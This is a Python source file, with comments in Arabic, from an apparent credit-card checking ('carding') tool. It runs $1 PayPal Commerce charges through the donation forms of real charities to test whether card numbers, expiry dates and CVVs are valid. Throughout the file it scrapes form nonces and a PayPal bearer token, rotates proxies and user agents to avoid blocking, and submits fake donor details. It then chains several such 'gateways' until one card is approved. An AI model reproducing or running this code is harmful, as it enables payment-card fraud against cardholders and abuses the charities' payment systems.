            'referer': 'https://www.sustaininghopeintl.org/donate/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        data = {
            'give-honeypot': '',
            'give-form-id-prefix': id_form1,
            'give-form-id': id_form2,
            'give-form-title': '',
            'give-current-url': 'https://www.sustaininghopeintl.org/donate/',
            'give-form-url': 'https://www.sustaininghopeintl.org/donate/',
            'give-form-minimum': '0.01',
            'give-form-maximum': '999999.99',
            'give-form-hash': nonec,
            'give-price-id': '3',
            'give-recurring-logged-in-only': '',
            'give-logged-in-only': '1',
            '_give_is_donation_recurring': '0',
            'give_recurring_donation_details': '{"give_recurring_option":"yes_donor"}',
            'give-amount': '1.00',
            'give_stripe_payment_method': '',
            'payment-mode': 'paypal-commerce',
            'give_first': 'DRGAM',
            'give_last': 'rights and',
            'give_email': 'drgam22@gmail.com',
            'card_name': 'drgam ',
            'card_exp_month': '',
            'card_exp_year': '',
            'give_action': 'purchase',
            'give-gateway': 'paypal-commerce',
            'action': 'give_process_donation',
            'give_ajax': 'true',
        }
        
        try:
            session.post(
                'https://www.sustaininghopeintl.org/wp-admin/admin-ajax.php',
                headers=headers,
                data=data,
                timeout=30
            )
        except:
            pass

        # الخطوة 3: إنشاء الطلب مع PayPal
        multipart_data = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, id_form1),
            'give-form-id': (None, id_form2),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://www.sustaininghopeintl.org/donate/'),
            'give-form-url': (None, 'https://www.sustaininghopeintl.org/donate/'),
            'give-form-minimum': (None, '0.01'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, nonec),
            'give-price-id': (None, '3'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '1.00'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'DRGAM'),
            'give_last': (None, 'rights and'),
            'give_email': (None, 'drgam22@gmail.com'),
            'card_name': (None, 'drgam '),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        })
        
        headers = {
            'content-type': multipart_data.content_type,
            'origin': 'https://www.sustaininghopeintl.org/',
            'referer': 'https://www.sustaininghopeintl.org/donate/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
        }
        
        try:
            response = session.post(
                'https://www.sustaininghopeintl.org/wp-admin/admin-ajax.php',
                params={'action': 'give_paypal_commerce_create_order'},
                headers=headers,
                data=multipart_data,
                timeout=30
            )
            
            if response.status_code != 200:
                return {'status': 'error', 'message': 'ORDER_CREATE_FAILED', 'result_type': 'ERROR', 'card_info': card_info}
                
            resp_json = response.json()
            if 'data' not in resp_json or 'id' not in resp_json['data']:
                return {'status': 'error', 'message': 'ORDER_CREATE_ERROR', 'result_type': 'ERROR', 'card_info': card_info}
                
            tok = resp_json['data']['id']
            
            # الخطوة 4: محاولة تأكيد الدفع مع PayPal
            try:
                headers_paypal = {
                    'authority': 'api.paypal.com',
                    'accept': 'application/json',
                    'authorization': f'Bearer {au}',
                    'content-type': 'application/json',
                    'origin': 'https://www.sustaininghopeintl.org/',
                    'referer': 'https://www.sustaininghopeintl.org/',
                    'user-agent': user,
                }

                json_confirm = {
                    'payment_source': {
                        'card': {
                            'number': card_number,
                            'expiry': f'20{year_short}-{month}',
                            'security_code': cvv,
                            'name': 'DRGAM User',
                            'attributes': {
                                'verification': {
                                    'method': 'SCA_WHEN_REQUIRED',
                                }
                            }
                        }
                    }
                }

                confirm_response = session.post(
                    f'https://api.paypal.com/v2/checkout/orders/{tok}/confirm-payment-source',
                    headers=headers_paypal,
                    json=json_confirm,
                    timeout=30
                )
                
                if confirm_response.status_code == 200:
                    confirm_json = confirm_response.json()
                    if confirm_json.get('status') == 'PAYER_ACTION_REQUIRED':
                        for link in confirm_json.get('links', []):
                            if link.get('rel') == 'payer-action':
                                try:
                                    session.get(link['href'], headers={'user-agent': user}, timeout=30)
                                except:
                                    pass
                                break
            except:
                pass
                    
        except:
            return {'status': 'error', 'message': 'ORDER_CREATE_ERROR', 'result_type': 'ERROR', 'card_info': card_info}

        # الخطوة 5: إكمال الطلب مع الموقع
        multipart_data = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, id_form1),
            'give-form-id': (None, id_form2),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://www.sustaininghopeintl.org/donate/'),
            'give-form-url': (None, 'https://www.sustaininghopeintl.org/donate/'),
            'give-form-minimum': (None, '0.01'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, nonec),
            'give-price-id': (None, '3'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '1.00'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'DRGAM'),
            'give_last': (None, 'rights and'),
            'give_email': (None, 'drgam22@gmail.com'),
            'card_name': (None, 'drgam '),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        })
        
        headers = {
            'content-type': multipart_data.content_type,
            'origin': 'https://www.feedthebirds.org.uk',
            'referer': 'https://www.sustaininghopeintl.org/donate/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
        }
        
        try:
            response = session.post(
                'https://www.sustaininghopeintl.org/wp-admin/admin-ajax.php',
                params={'action': 'give_paypal_commerce_approve_order', 'order': tok},
                headers=headers,
                data=multipart_data,
                timeout=30
            )
        except:
            if proxy_str: release_proxy(proxy_str)
            return {'status': 'error', 'message': 'FINAL_REQUEST_FAILED', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}

        if proxy_str: release_proxy(proxy_str)

        return parse_paypal_response(response.text, card_info, proxy_display)
            
    except Exception as e:
        return {
            'status': 'error',
            'message': f"ERROR: {str(e)}",
            'result_type': 'ERROR',
            'card_info': {},
            'proxy_ip': get_current_proxy_ip()
        }
# ==================== بوابة Hillsborough Christian ====================
def mon3(ccx):
    """
    Hillsborough Christian Gateway - Scholarship Fund Donation 1.00$
    مع استخدام البروكسي
    """
    try:
        parts = ccx.strip().split('|')
        if len(parts) != 4:
            return {
                'status': 'error',
                'message': 'Invalid card format. Expected NUMBER|MONTH|YEAR|CVC',
                'result_type': 'ERROR',
                'card_info': {}
            }

        card_number = parts[0].strip()
        month = parts[1].strip().zfill(2)
        year = parts[2].strip()
        cvv = parts[3].strip()

        # التحقق من BIN المحظور قبل أي شيء
        bin_number = card_number[:6]
        bin_info = get_cached_bin_info(card_number)
        card_info = {
            'scheme': bin_info['brand'],
            'type': bin_info['type'],
            'prepaid': 'N/A',
            'country_code_2_char': bin_info.get('country_code', ''),
            'country_full_name': bin_info['country_name'],
            'country_flag': bin_info['country_flag'],
            'bank_name': bin_info['bank'],
            'level': bin_info['level'],
            'bin_format': bin_info['bin_format']
        }
        
        if is_bin_blocked(bin_number):
            return {
                'status': 'declined',
                'message': 'BIN is blocked',
                'result_type': 'BLOCKED',
                'card_info': card_info,
                'proxy_ip': get_current_proxy_ip()
            }

        # معالجة السنة
        if len(year) == 2:
            year_full = f"20{year}"
            year_short = year
        elif len(year) == 4:
            year_full = year
            year_short = year[2:]
        else:
            return {'status': 'error', 'message': 'Invalid year', 'result_type': 'ERROR', 'card_info': card_info}

        # الحصول على بروكسي من الملف مع نظام Retry
        proxy_str = None
        session = None
        response = None
        
        for attempt in range(3):
            proxy_str = get_available_proxy(ip_only=True)
            proxy_display = get_proxy_display_name(proxy_str) if proxy_str else DIRECT_CONNECTION_LABEL
            try:
                session = create_session_with_proxy(proxy_str)
                user = user_agent_generator.get_random_user_agent()
                response = session.get('https://whynotfoundation.org/donations/donate-v2/', headers={'user-agent': user}, timeout=30)
                if response.status_code == 200: break
            except Exception as e:
                if proxy_str: release_proxy(proxy_str)
                if attempt == 2:
                    proxy_str = None
                    proxy_display = DIRECT_CONNECTION_LABEL
                    session = create_session_with_proxy(None)
                    try:
                        response = session.get('https://whynotfoundation.org/donations/donate-v2/', headers={'user-agent': user_agent_generator.get_random_user_agent()}, timeout=30)
                    except:
                        return {'status': 'error', 'message': 'SITE_CONNECTION_ERROR', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}
                time.sleep(1)

        # استخراج البيانات من الصفحة
        try:
            id_form1_match = re.search(r'name="give-form-id-prefix" value="(.*?)"', response.text)
            id_form2_match = re.search(r'name="give-form-id" value="(.*?)"', response.text)
            nonec_match = re.search(r'name="give-form-hash" value="(.*?)"', response.text)
            enc_match = re.search(r'"data-client-token":"(.*?)"', response.text)
            
            if not all([id_form1_match, id_form2_match, nonec_match, enc_match]):
                print(f"[{proxy_display}] mon3 BLOCKED - Details:")
                if not id_form1_match: print(f"[{proxy_display}] - Missing id_form1")
                if not id_form2_match: print(f"[{proxy_display}] - Missing id_form2")
                if not nonec_match: print(f"[{proxy_display}] - Missing nonec")
                if not enc_match: print(f"[{proxy_display}] - Missing enc")
                if proxy_str: 
                    release_proxy(proxy_str)
                    remove_dead_proxy(proxy_str)
                return {'status': 'error', 'message': 'SITE_BLOCKED', 'result_type': 'PROXY_ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}
            
            id_form1 = id_form1_match.group(1)
            id_form2 = id_form2_match.group(1)
            nonec = nonec_match.group(1)
            enc = enc_match.group(1)
            
            dec = base64.b64decode(enc).decode('utf-8')
            au_match = re.search(r'"accessToken":"(.*?)"', dec)
            if not au_match:
                if proxy_str: release_proxy(proxy_str)
                return {'status': 'error', 'message': 'TOKEN_FAILED', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}
            au = au_match.group(1)
        except:
            if proxy_str: release_proxy(proxy_str)
            return {'status': 'error', 'message': 'EXTRACTION_ERROR', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}

        # الخطوة 2: إرسال الطلب الأولي
        headers = {
            'origin': 'https://whynotfoundation.org/',
            'referer': 'https://whynotfoundation.org/donations/donate-v2/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        data = {
            'give-honeypot': '',
            'give-form-id-prefix': id_form1,
            'give-form-id': id_form2,
            'give-form-title': '',
            'give-current-url': 'https://whynotfoundation.org/donations/donate-v2/',
            'give-form-url': 'https://whynotfoundation.org/donations/donate-v2/',
            'give-form-minimum': '0.01',
            'give-form-maximum': '999999.99',
            'give-form-hash': nonec,
            'give-price-id': '3',
            'give-recurring-logged-in-only': '',
            'give-logged-in-only': '1',
            '_give_is_donation_recurring': '0',
            'give_recurring_donation_details': '{"give_recurring_option":"yes_donor"}',
            'give-amount': '1.00',
            'give_stripe_payment_method': '',
            'payment-mode': 'paypal-commerce',
            'give_first': 'DRGAM',
            'give_last': 'rights and',
            'give_email': 'drgam22@gmail.com',
            'card_name': 'drgam ',
            'card_exp_month': '',
            'card_exp_year': '',
            'give_action': 'purchase',
            'give-gateway': 'paypal-commerce',
            'action': 'give_process_donation',
            'give_ajax': 'true',
        }
        
        try:
            session.post(
                'https://whynotfoundation.org/wp-admin/admin-ajax.php',
                headers=headers,
                data=data,
                timeout=30
            )
        except:
            pass

        # الخطوة 3: إنشاء الطلب مع PayPal (تم تصحيح الحقول لضمان نجاح العملية)
        multipart_data = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, str(id_form1)),
            'give-form-id': (None, str(id_form2)),
            'give-form-title': (None, 'Support the Movement'),
            'give-current-url': (None, 'https://whynotfoundation.org/donations/donate-v2/'),
            'give-form-url': (None, 'https://whynotfoundation.org/donations/donate-v2/'),
            'give-form-minimum': (None, '1.00'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, str(nonec)),
            'give-price-id': (None, 'custom'),
            'give-amount': (None, '1.00'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'John'),
            'give_last': (None, 'Doe'),
            'give_email': (None, f'john{random.randint(100,999)}@gmail.com'),
            'card_name': (None, 'John Doe'),
            'give-gateway': (None, 'paypal-commerce'),
            'action': (None, 'give_paypal_commerce_create_order'),
            'give_ajax': (None, 'true')
        })
        
        headers = {
            'content-type': multipart_data.content_type,
            'origin': 'https://whynotfoundation.org/',
            'referer': 'https://whynotfoundation.org/donations/donate-v2/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
        }
        
        try:
            response = session.post(
                'https://whynotfoundation.org/wp-admin/admin-ajax.php',
                params={'action': 'give_paypal_commerce_create_order'},
                headers=headers,
                data=multipart_data,
                timeout=30
            )
            
            if response.status_code != 200:
                return {'status': 'error', 'message': 'ORDER_CREATE_FAILED', 'result_type': 'ERROR', 'card_info': card_info}
                
            resp_json = response.json()
            if 'data' not in resp_json or 'id' not in resp_json['data']:
                return {'status': 'error', 'message': 'ORDER_CREATE_ERROR', 'result_type': 'ERROR', 'card_info': card_info}
                
            tok = resp_json['data']['id']
            
            # الخطوة 4: محاولة تأكيد الدفع مع PayPal
            try:
                headers_paypal = {
                    'authority': 'api.paypal.com',
                    'accept': 'application/json',
                    'authorization': f'Bearer {au}',
                    'content-type': 'application/json',
                    'origin': 'https://whynotfoundation.org/',
                    'referer': 'https://whynotfoundation.org/',
                    'user-agent': user,
                }

                json_confirm = {
                    'payment_source': {
                        'card': {
                            'number': card_number,
                            'expiry': f'20{year_short}-{month}',
                            'security_code': cvv,
                            'name': 'DRGAM User',
                            'attributes': {
                                'verification': {
                                    'method': 'SCA_WHEN_REQUIRED',
                                }
                            }
                        }
                    }
                }

                confirm_response = session.post(
                    f'https://api.paypal.com/v2/checkout/orders/{tok}/confirm-payment-source',
                    headers=headers_paypal,
                    json=json_confirm,
                    timeout=30
                )
                
                if confirm_response.status_code == 200:
                    confirm_json = confirm_response.json()
                    if confirm_json.get('status') == 'PAYER_ACTION_REQUIRED':
                        for link in confirm_json.get('links', []):
                            if link.get('rel') == 'payer-action':
                                try:
                                    session.get(link['href'], headers={'user-agent': user}, timeout=30)
                                except:
                                    pass
                                break
            except:
                pass
                    
        except:
            return {'status': 'error', 'message': 'ORDER_CREATE_ERROR', 'result_type': 'ERROR', 'card_info': card_info}

        # الخطوة 5: إكمال الطلب مع الموقع (تم تصحيح الحقول لضمان نجاح العملية)
        multipart_data = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, str(id_form1)),
            'give-form-id': (None, str(id_form2)),
            'give-form-title': (None, 'Support the Movement'),
            'give-current-url': (None, 'https://whynotfoundation.org/donations/donate-v2/'),
            'give-form-url': (None, 'https://whynotfoundation.org/donations/donate-v2/'),
            'give-form-minimum': (None, '1.00'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, str(nonec)),
            'give-price-id': (None, 'custom'),
            'give-amount': (None, '1.00'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'John'),
            'give_last': (None, 'Doe'),
            'give_email': (None, f'john{random.randint(100,999)}@gmail.com'),
            'card_name': (None, 'John Doe'),
            'give-gateway': (None, 'paypal-commerce'),
            'action': (None, 'give_paypal_commerce_approve_order'),
            'give_ajax': (None, 'true')
        })
        
        headers = {
            'content-type': multipart_data.content_type,
            'origin': 'https://whynotfoundation.org/',
            'referer': 'https://whynotfoundation.org/donations/donate-v2/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
        }
        
        try:
            response = session.post(
                'https://whynotfoundation.org/wp-admin/admin-ajax.php',
                params={'action': 'give_paypal_commerce_approve_order', 'order': tok},
                headers=headers,
                data=multipart_data,
                timeout=30
            )
        except:
            if proxy_str: release_proxy(proxy_str)
            return {'status': 'error', 'message': 'FINAL_REQUEST_FAILED', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}

        if proxy_str: release_proxy(proxy_str)

        return parse_paypal_response(response.text, card_info, proxy_display)
            
    except Exception as e:
        return {
            'status': 'error',
            'message': f"ERROR: {str(e)}",
            'result_type': 'ERROR',
            'card_info': {},
            'proxy_ip': get_current_proxy_ip()
        }

# ==================== قائمة البوابات المدمجة ====================
BUILTIN_CHARGE_GATEWAYS = [
    mon2,           # الأول (كان خامساً)
    mon3,       # الثاني (كان رابعاً)
    mon1,          # الثالث (كان ثالثاً)
    gateway_helphampton,            # الرابع (كان ثانياً)
    mejorCharge                      # الخامس (كان أولاً)
]  # mejorCharge1 غير مدرجة هنا - منفصلة

# ==================== إدارة البوابات الديناميكية ====================
dynamic_gateways = []

def load_dynamic_gateways():
    """تحميل جميع البوابات من مجلد user_gateways/"""
    global dynamic_gateways
    dynamic_gateways = []
    folder = 'user_gateways'
    if not os.path.exists(folder):
        os.makedirs(folder)
    for filename in os.listdir(folder):
        if filename.endswith('.py'):
            module_name = filename[:-3]
            filepath = os.path.join(folder, filename)
            try:
                spec = importlib.util.spec_from_file_location(module_name, filepath)
                module = importlib.util.module_from_spec(spec)
                spec.loader.exec_module(module)
                if hasattr(module, 'charge_gateway'):
                    dynamic_gateways.append(module.charge_gateway)
                    logging.info(f"Loaded dynamic gateway: {module_name}")
            except Exception as e:
                logging.error(f"Failed to load gateway {filename}: {e}")

def reload_dynamic_gateways():
    """إعادة تحميل البوابات الديناميكية (بعد إضافة ملف جديد)"""
    load_dynamic_gateways()

load_dynamic_gateways()

def should_retry(result):
    """تحديد ما إذا كانت النتيجة تستدعي تجربة بوابة تالية"""
    if result.get('status') != 'approved':
        msg = result.get('message', '').upper()
        retry_patterns = [
            'PAYER_CANNOT_PAY', 
            'ORDER_NOT_APPROVED', 
            'ORDER_CREATE_ERROR',
            'INVALID_TRANSACTION'
        ]
        if any(pattern in msg for pattern in retry_patterns):
            return True
        if 'ERROR' in msg or 'EXCEPTION' in msg or 'TIMEOUT' in msg or 'FAILED' in msg:
            return True
    return False

def mejorChargeChained(card):
    """تجربة جميع بوابات الشحن بالترتيب حتى الحصول على نتيجة غير قابلة للتكرار"""
    gateways = BUILTIN_CHARGE_GATEWAYS + dynamic_gateways
    last_result = None
    
    for i, gw in enumerate(gateways):
        try:
            gw_name = gw.__name__ if hasattr(gw, '__name__') else f'Gateway_{i}'
            logging.info(f"Trying gateway {gw_name} for card {card[:6]}...")
            
            result = gw(card)
            logging.info(f"Gateway {gw_name} returned: {result.get('status')} - {result.get('message')}")
            
            if result.get('status') == 'approved':
                return result
            elif not should_retry(result):
                return result
            
            last_result = result
            
        except Exception as e:
            error_msg = f"Gateway error: {str(e)}"
            logging.error(error_msg)
            last_result = {'status': 'error', 'message': error_msg, 'result_type': 'ERROR', 'card_info': {}}
    
    if last_result:
        return last_result
    
    return {'status': 'error', 'message': 'All gateways failed', 'result_type': 'ERROR', 'card_info': {}}